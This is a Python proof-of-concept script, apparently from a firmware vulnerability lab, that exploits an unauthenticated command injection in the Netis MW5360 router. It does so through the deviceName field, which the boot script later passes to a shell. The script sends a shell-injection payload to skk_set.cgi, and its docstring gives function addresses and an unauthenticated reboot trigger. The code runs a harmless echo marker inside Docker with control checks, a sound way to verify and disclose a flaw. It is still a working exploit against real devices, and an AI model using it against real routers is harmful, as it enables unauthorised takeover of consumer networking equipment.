#!/usr/bin/env python3
"""VULN-mw5360-36 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the MIB field deviceName, executed by cscripts startup.sh (CWE-78).

Vendor /bin/script/*.sh are all symlinks to the vendor ELF /bin/script/cscripts
(MIPS32-LE, uClibc, 173 KB).  Invoked with argv[0] ending in startup.sh it runs
call_startup (0x4112c0), the boot script /etc/init.d/rcS line 50 launches as

    /bin/script/startup.sh $restore_tag &

call_startup reads the MIB (oid 0x158, deviceName, 65-byte string) at 0x4113c8
and hands it to RunSystemCmd without quotes or escaping (0x4113f4):

    RunSystemCmd("hostname %s &", deviceName)        ; startup.c line 0x2ac (684)

`hostname %s &` goes to /bin/sh, so a `;` in deviceName terminates the command
and the rest is executed.  deviceName is settable by the unauthenticated
skk_set.cgi path (loop_set, same field table as VULN-mw5360-01..04); the
device reboots on any of the usual paths (admin reboot, or the unauth
`skk_set.cgi reboot_set=1` branch -> RunSystemCmd("reboot"), netis.cgi 0x4198a8)
and on boot rcS runs startup.sh -> injected command.

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/startup.sh cannot
be executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel binfmt
magic requires 0), so the RunSystemCmd call that nets the script fails with
exec-format errors.  The PoC therefore invokes the very same vendor script
directly under /qemu-mipsel-static, with the argv rcS passes:

    docker exec <container> /hostbin/busybox timeout 8 \
        /qemu-mipsel-static /bin/script/startup.sh 1

(rcS line 16 `restore_tag=1`; startup.sh without argv[1] crashes dereferencing
NULL.)  The script then loops on "Detecting tty devices status ..." forever,
hence the busybox timeout -- the injected echo has already run by then.

Checks (all must hold for PASS):
  1. baseline: the marker file does not already contain this run's nonce;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign deviceName=MW5360 -> ["SUCCESS"], startup.sh -> no nonce;
  4. control: payload stored via skk_set but startup.sh not run -> no nonce;
  5. trigger: deviceName = a;echo${IFS}<nonce>>/tmp/r36;# stored via skk_set,
     then startup.sh runs -> /tmp/r36 contains exactly the nonce.

Usage:
    python3 poc/vuln-mw5360-36-cmdinj-devicename-hostname.py --target http://127.0.0.1:56538
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-36-cmdinj-devicename-hostname.py --target 127.0.0.1 --port 56538
"""
import argparse
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
MARKER = "/tmp/r36"
SCRIPT = "/bin/script/startup.sh"
QEMU = "/qemu-mipsel-static"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def payload_for(n):
    """deviceName payload: break out of `hostname %s &` and echo the nonce."""
    return "a;echo${IFS}" + n + ">" + MARKER + ";#"


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_startup(container):
    """Lab workaround: run the vendor script the way rcS does (argv 1 = restore_tag)."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "8",
                            QEMU, SCRIPT, "1"], capture_output=True, timeout=60)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def post_devname(base, value):
    body = urllib.parse.urlencode({"time_set": "1", "deviceName": value}).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def read_marker(container):
    rc, out = dexe(container, "cat %s 2>/dev/null || true" % MARKER)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    print("target=%s nonce=%s" % (base, n or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # 1) baseline: marker must not already hold this run's nonce
    out = read_marker(container)
    checks.add("baseline: marker does not contain this run's nonce",
               not (n and n in out), "marker=%s content=%r" % (MARKER, out.strip()[:60]))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: benign deviceName (the shipped default)
    st, body = post_devname(base, "MW5360")
    rc, sout = run_startup(container)
    out = read_marker(container)
    checks.add("control: benign deviceName=MW5360 -> SUCCESS, startup.sh writes no nonce",
               st == 200 and "SUCCESS" in body and not (n and n in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 4) control: payload stored via skk_set, but startup.sh not run yet
    pl = payload_for(n)
    if len(pl) >= 65:
        print("[FAIL] payload too long for the 65-byte deviceName field: %d" % len(pl))
        finish("FAIL", "payload too long: %d >= 65" % len(pl))
    st, body = post_devname(base, pl)
    out = read_marker(container)
    checks.add("control: payload stored in MIB but startup.sh not run -> no nonce",
               st == 200 and "SUCCESS" in body and not (n and n in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 4b) skk_get reflects the stored value (proves the field really is deviceName)
    st, body = http_request(base + "/cgi-bin/skk_get.cgi")
    checks.add("deviceName in MIB equals the payload (skk_get)",
               ('"deviceName":"' + pl + '"') in body,
               "HTTP %d payload_len=%d" % (st, len(pl)))

    # 5) trigger: run startup.sh -> hostname %s & -> injected echo
    rc, sout = run_startup(container)
    out = read_marker(container)
    print("startup.sh output tail: %r" % sout[-200:])
    checks.add("trigger: startup.sh ran the injected command - marker contains the nonce",
               bool(n) and n in out, "marker=%s content=%r" % (MARKER, out.strip()[:80]))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s time_set=1&deviceName=<payload> wrote deviceName (oid 0x158) in the MIB; "
          "cscripts startup.sh call_startup 0x4112c0 built 'hostname %%s &' from it and ran it: "
          "marker %s contains the nonce; benign and no-trigger controls wrote no nonce; login_flag=0"
          % (SET_PATH, MARKER))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
